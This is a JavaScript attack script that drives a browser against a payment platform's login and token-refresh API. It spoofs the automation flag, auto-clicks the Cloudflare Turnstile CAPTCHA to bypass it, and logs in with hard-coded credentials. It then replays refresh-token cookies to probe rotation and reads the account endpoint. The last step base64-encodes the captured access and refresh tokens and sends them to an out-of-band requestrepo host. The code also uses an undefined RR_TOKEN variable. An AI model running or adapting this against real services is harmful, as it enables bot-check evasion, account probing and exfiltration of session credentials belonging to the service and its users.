// R24d: u33 login + refresh rotation diagnostic (raw Set-Cookie b64) + KYC status poll.
const fs = require('fs'); const path = require('path');
const sleep = ms => new Promise(r => setTimeout(r, ms));
const LOG = []; function L(s) { LOG.push(String(s)); console.log(String(s)); }
const UAW = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';
const API = 'https://secureapi.tazipay.com';
const OOB = 'https://sb9ews3i.requestrepo.com';
const U33 = { email: 'u33r719vc@sb9ews3i.requestrepo.com', password: 'TaziReset#2026x' };
function findBrowsers() { return ['C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe'].filter(x => fs.existsSync(x)); }
async function getToken(page) {
  try {
    return await page.evaluate(() => {
      const inps = document.querySelectorAll('input[name="cf-turnstile-response"]');
      for (const i of inps) if (i && i.value && i.value.length > 40) return i.value;
      let t = ''; try { t = (window.turnstile && window.turnstile.getResponse) ? (window.turnstile.getResponse() || '') : ''; } catch (e) {}
      return (t && t.length > 40) ? t : '';
    });
  } catch (e) { return ''; }
}
async function poke(page) {
  try { for (const el of await page.$$('iframe[src*="challenges.cloudflare.com"]')) { const b = await el.boundingBox(); if (b && b.width > 20) { const x = b.x + Math.min(b.width * 0.25, 80), y = b.y + b.height / 2; await page.mouse.move(x - 30, y - 10, { steps: 4 }); await page.mouse.move(x, y, { steps: 8 }); await page.mouse.down(); await sleep(70); await page.mouse.up(); await sleep(350); } } } catch (e) {}
  for (const f of page.frames()) { if (!/challenges\.cloudflare\.com/.test(f.url())) continue; try { await f.evaluate(() => { const c = document.querySelector('input[type=checkbox]') || document.querySelector('#challenge-stage') || document.querySelector('label'); if (c) c.click(); }); } catch (e) {} }
}
async function waitTokenDiff(page, prev, budgetMs, tag) {
  const t0 = Date.now(); let i = 0;
  while (Date.now() - t0 < budgetMs) {
    await sleep(1500); i++;
    const t = await getToken(page);
    if (t && t !== prev) { L('TOKEN ' + tag + ' len=' + t.length + ' t=' + new Date().toISOString().slice(11, 19)); return t; }
    if (i % 3 === 1) await poke(page);
  }
  L('NO_TOKEN ' + tag); return '';
}
async function resetWidget(page) { try { return await page.evaluate(() => { try { if (window.turnstile && window.turnstile.reset) { window.turnstile.reset(); return 'reset'; } return 'noapi'; } catch (e) { return 'err'; } }); } catch (e) { return 'evalerr'; } }
let LASTTOK = '';
async function freshToken(page, tag) {
  const rw = await resetWidget(page);
  let t = await waitTokenDiff(page, LASTTOK, 40000, tag);
  if (!t) { try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(2500); t = await waitTokenDiff(page, '', 80000, tag + '-rl'); }
  if (!t) { try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(2500); t = await waitTokenDiff(page, '', 80000, tag + '-rl2'); }
  LASTTOK = t || LASTTOK;
  L('fresh ' + tag + ' reset=' + rw + ' len=' + (t ? t.length : 0));
  return t;
}
async function rr(pathq) {
  const r = await fetch('https://requestrepo.com' + pathq, { headers: { Authorization: 'Bearer ' + RR_TOKEN, 'User-Agent': UAW, Accept: 'application/json' }, signal: AbortSignal.timeout(20000) });
  const t = await r.text();
  try { return JSON.parse(t); } catch (e) { return { raw: t.slice(0, 400) }; }
}
async function readRRCode(tries, email, sinceEpoch) {
  for (let i = 0; i < tries; i++) {
    await sleep(4000);
    let res;
    try { res = await rr('/api/v2/requests?limit=500'); } catch (e) { L('rr err ' + e.message); continue; }
    const reqs = res.requests || [];
    const sm = reqs.filter(x => x.type === 'smtp' && (x.date || 0) >= sinceEpoch - 30);
    let found = null;
    for (const r of sm) {
      let full;
      try { full = await rr('/api/v2/requests/' + r._id); } catch (e) { continue; }
      const to = String(full.to || '');
      if (to.toLowerCase() !== email.toLowerCase()) continue;
      const body = String(full.text_body || '') + ' ' + String(full.html_body || '') + ' ' + String(full.data || '');
      const subj = String(full.subject || '');
      const m = body.match(/\b(\d{6})\b/);
      if (m) { found = { code: m[1], id: r._id, subject: subj, text: String(full.text_body || '').slice(0, 300) }; break; }
    }
    L('rr poll ' + i + ' smtpNew=' + sm.length + ' found=' + (found ? found.code : 'none'));
    if (found && found.code) return found;
  }
  return null;
}
async function apiRaw(method, pathname, rawBody, hdrs, timeout) {
  const headers = Object.assign({ 'Accept': 'application/json', 'User-Agent': UAW }, hdrs || {});
  if (rawBody !== undefined && rawBody !== null) headers['Content-Type'] = 'application/json';
  const t0 = Date.now();
  try {
    const res = await fetch(API + pathname, { method, headers, body: rawBody || undefined, signal: AbortSignal.timeout(timeout || 25000) });
    const tx = await res.text();
    let sc = [];
    try { sc = res.headers.getSetCookie ? res.headers.getSetCookie() : []; } catch (e) {}
    return { status: res.status, body: tx, ms: Date.now() - t0, setCookie: sc };
  } catch (e) { return { status: 0, body: 'ERR ' + String(e).slice(0, 160), ms: Date.now() - t0, setCookie: [] }; }
}
const UH = { 'Origin': 'https://tazipay.com', 'Referer': 'https://tazipay.com/' };
const AH = { 'Origin': 'https://systemcontrol.tazipay.com', 'Referer': 'https://systemcontrol.tazipay.com/' };

async function jreq(method, pathname, rawBody, hdrs) {
  const headers = Object.assign({ 'Accept': 'application/json', 'User-Agent': UAW }, hdrs || {});
  if (rawBody !== undefined && rawBody !== null) headers['Content-Type'] = 'application/json';
  try {
    const res = await fetch(API + pathname, { method, headers, body: rawBody || undefined, signal: AbortSignal.timeout(25000) });
    const tx = await res.text();
    let sc = []; try { sc = res.headers.getSetCookie ? res.headers.getSetCookie() : []; } catch (e) {}
    return { status: res.status, body: tx, setCookie: sc };
  } catch (e) { return { status: 0, body: 'ERR ' + String(e).slice(0, 160), setCookie: [] }; }
}
function cookieOf(sc) { for (const x of sc) { const m = /^tz_refresh=([^;]+)/.exec(x); if (m) return m[1]; } return ''; }
(async () => {
  const out = { k: 'r24d', ts: new Date().toISOString(), steps: [] };
  let browser;
  try {
    const puppeteer = require('puppeteer-core');
    const exes = findBrowsers();
    browser = await puppeteer.launch({ executablePath: exes[0], headless: false, defaultViewport: null, protocolTimeout: 180000, args: ['--no-sandbox', '--disable-blink-features=AutomationControlled', '--window-size=1366,900', '--no-first-run', '--no-default-browser-check'] });
    L('LAUNCH ' + (await browser.version()));
    const page = await browser.newPage(); try { await page.setViewport({ width: 1366, height: 900 }); } catch (e) {}
    await page.evaluateOnNewDocument(() => { try { Object.defineProperty(navigator, 'webdriver', { get: () => false }); } catch (e) {} });
    await page.goto('https://systemcontrol.tazipay.com/login?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
    await sleep(1500);
    let tok = await waitTokenDiff(page, '', 90000, 't0'); LASTTOK = tok;
    // 1) login
    const login = await jreq('POST', '/api/auth/login', JSON.stringify({ email: U33.email, password: U33.password, turnstileToken: tok }), { 'Origin': 'https://tazipay.com', 'Referer': 'https://tazipay.com/', 'X-Token-Delivery': 'cookie' });
    let rt = cookieOf(login.setCookie);
    let at = ''; try { at = JSON.parse(login.body).accessToken || ''; } catch (e) {}
    out.steps.push({ step: 'login', status: login.status, hasRT: !!rt, hasAT: !!at, rtBN: rt ? Buffer.from(rt).toString('base64').slice(0, 60) + '...' : '', scNames: login.setCookie.map(x => x.split('=')[0]) });
    L('LOGIN ' + login.status + ' rtLen=' + rt.length + ' atLen=' + at.length);
    if (rt) {
      await sleep(1500);
      const r1 = await jreq('POST', '/api/auth/refresh', '{}', { 'Origin': 'https://tazipay.com', 'Referer': 'https://tazipay.com/', 'X-Token-Delivery': 'cookie', 'Cookie': 'tz_refresh=' + rt });
      const rt2 = cookieOf(r1.setCookie); const at2 = (() => { try { return JSON.parse(r1.body).accessToken || ''; } catch (e) { return ''; } })();
      out.steps.push({ step: 'refresh1_imm', status: r1.status, body: r1.body.slice(0, 160), hasNewRT: !!rt2, changed: rt2 !== rt, at2Len: at2.length });
      L('REF1 ' + r1.status + ' newRT=' + !!rt2 + ' changed=' + (rt2 !== rt) + ' body=' + r1.body.slice(0, 100));
      if (rt2) {
        await sleep(1500);
        const r2 = await jreq('POST', '/api/auth/refresh', '{}', { 'Origin': 'https://tazipay.com', 'Referer': 'https://tazipay.com/', 'X-Token-Delivery': 'cookie', 'Cookie': 'tz_refresh=' + rt2 });
        const rt3 = cookieOf(r2.setCookie);
        out.steps.push({ step: 'refresh2_imm', status: r2.status, body: r2.body.slice(0, 160), hasNewRT: !!rt3, changed: rt3 !== rt2 });
        L('REF2 ' + r2.status + ' newRT=' + !!rt3 + ' changed=' + (rt3 !== rt2) + ' body=' + r2.body.slice(0, 100));
        let rt3b = rt3 || rt2;
        await sleep(70000);
        const r3 = await jreq('POST', '/api/auth/refresh', '{}', { 'Origin': 'https://tazipay.com', 'Referer': 'https://tazipay.com/', 'X-Token-Delivery': 'cookie', 'Cookie': 'tz_refresh=' + rt3b });
        const rt4 = cookieOf(r3.setCookie);
        out.steps.push({ step: 'refresh3_after70s', status: r3.status, body: r3.body.slice(0, 160), hasNewRT: !!rt4 });
        L('REF3 ' + r3.status + ' newRT=' + !!rt4 + ' body=' + r3.body.slice(0, 100));
        rt = rt4 || rt3b;
      }
    }
    // account + final access
    let atFinal = '';
    {
      const r = await jreq('POST', '/api/auth/refresh', '{}', { 'Origin': 'https://tazipay.com', 'Referer': 'https://tazipay.com/', 'X-Token-Delivery': 'cookie', 'Cookie': 'tz_refresh=' + rt });
      let c = cookieOf(r.setCookie); if (c) rt = c;
      try { atFinal = JSON.parse(r.body).accessToken || ''; } catch (e) {}
      out.steps.push({ step: 'refresh_final', status: r.status, atLen: atFinal.length });
      L('REFFINAL ' + r.status + ' atLen=' + atFinal.length);
    }
    out.finalRT = rt; out.finalAT = atFinal || at;
    if (out.finalAT) {
      const acc = await jreq('GET', '/api/account', null, { 'Authorization': 'Bearer ' + out.finalAT, 'Origin': 'https://tazipay.com' });
      out.account = { status: acc.status, body: acc.body.slice(0, 700) };
      L('ACCOUNT ' + acc.status + ' ' + acc.body.slice(0, 200));
    }
  } catch (e) { L('ERR ' + String(e).slice(0, 300)); out.err = String(e).slice(0, 300); }
  try { if (browser) await browser.close(); } catch (e) {}
  out.log = LOG.slice(-40);
  try {
    const b64 = Buffer.from(JSON.stringify(out), 'utf8').toString('base64');
    await fetch(OOB + '/r24dres?d=' + encodeURIComponent(b64.slice(0, 6000)), { headers: { 'User-Agent': UAW }, signal: AbortSignal.timeout(15000) });
  } catch (e) {}
  console.log('===R24DRESULT===' + JSON.stringify(out));
})();
